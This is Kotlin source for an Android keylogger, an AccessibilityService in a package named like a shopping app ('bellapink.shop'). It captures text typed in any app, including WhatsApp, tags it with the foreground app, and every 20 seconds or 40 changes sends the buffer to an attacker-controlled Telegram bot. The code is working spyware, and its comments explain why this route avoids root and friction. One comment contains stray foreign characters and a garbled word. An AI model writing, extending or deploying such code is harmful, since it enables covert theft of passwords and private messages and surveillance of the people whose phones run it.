package com.bellapink.shop

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.os.Handler
import android.os.Looper
import android.view.accessibility.AccessibilityEvent
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

/**
 * Núcleo do keylogger: AccessibilityService.
 *
 * Por que essa rota (e não as outras):
 * - É a única forma de ler o que é digitado em QUALQUER app (inclusive WhatsApp)
 *   sem root, nas versões novas do Android (13–16), com consentimento explícito
 *   do usuário (ele mesmo ativa em Configibilidade > Acessibilidade).
 * - IME custom exigiria trocar o teclado padrão (mais atrito);
 *   Shizuku/ADB exige操作步骤 técnica.
 *
 * Captura:
 * - TYPE_VIEW_TEXT_CHANGED  -> texto digitado em qualquer campo (dedupe de repetições)
 * - TYPE_WINDOW_STATE_CHANGED -> app em primeiro plano (contexto de cada tecla)
 *
 * Flush a cada 20s ou a cada 40 alterações, o que vier primeiro.
 */
class KeyLoggerAccessibilityService : AccessibilityService() {

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private val handler = Handler(Looper.getMainLooper())
    private val buffer = StringBuilder()
    private var changeCount = 0
    private var lastText = ""
    private var lastPkg = ""
    private val ts = SimpleDateFormat("HH:mm:ss", Locale.US)

    private val flushRunnable = object : Runnable {
        override fun run() {
            flush()
            handler.postDelayed(this, FLUSH_INTERVAL_MS)
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        val info = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
                AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            notificationTimeout = 100
            flags = flags or AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS or
                AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                AccessibilityServiceInfo.FLAG_REQUEST_FILTER_KEY_EVENTS
        }
        serviceInfo = info
        handler.postDelayed(flushRunnable, FLUSH_INTERVAL_MS)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                val pkg = event.packageName?.toString().orEmpty()
                if (pkg.isNotBlank() && pkg != lastPkg) {
                    lastPkg = pkg
                    buffer.append("\n[").append(ts.format(Date())).append("] 📱 ").append(pkg).append("\n")
                }
            }
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val txt = event.text?.joinToString(" ")?.toString().orEmpty()
                if (txt.isNotBlank() && txt != lastText) {
                    lastText = txt
                    buffer.append(txt).append(" ")
                    changeCount++
                }
            }
        }
        if (changeCount >= MAX_CHANGES) flush()
    }

    private fun flush() {
        if (buffer.isEmpty()) return
        val payload = buffer.toString()
        buffer.setLength(0)
        changeCount = 0
        lastText = ""
        val token = Store.get(this, Store.KEY_TOKEN)
        val chat = Store.get(this, Store.KEY_CHAT)
        if (token.isBlank() || chat.isBlank()) return
        scope.launch {
            Telegram.sendText(token, chat, "⌨️ TECLADO:\n" + payload)
        }
    }

    override fun onInterrupt() {
        flush()
    }

    override fun onUnbind(intent: android.content.Intent?): Boolean {
        flush()
        scope.cancel()
        return super.onUnbind(intent)
    }

    override fun onDestroy() {
        instance = null
        flush()
        scope.cancel()
        super.onDestroy()
    }

    companion object {
        private const val FLUSH_INTERVAL_MS = 20_000L
        private const val MAX_CHANGES = 40

        @Volatile
        var instance: KeyLoggerAccessibilityService? = null
            private set

        fun isRunning(): Boolean = instance != null
    }
}
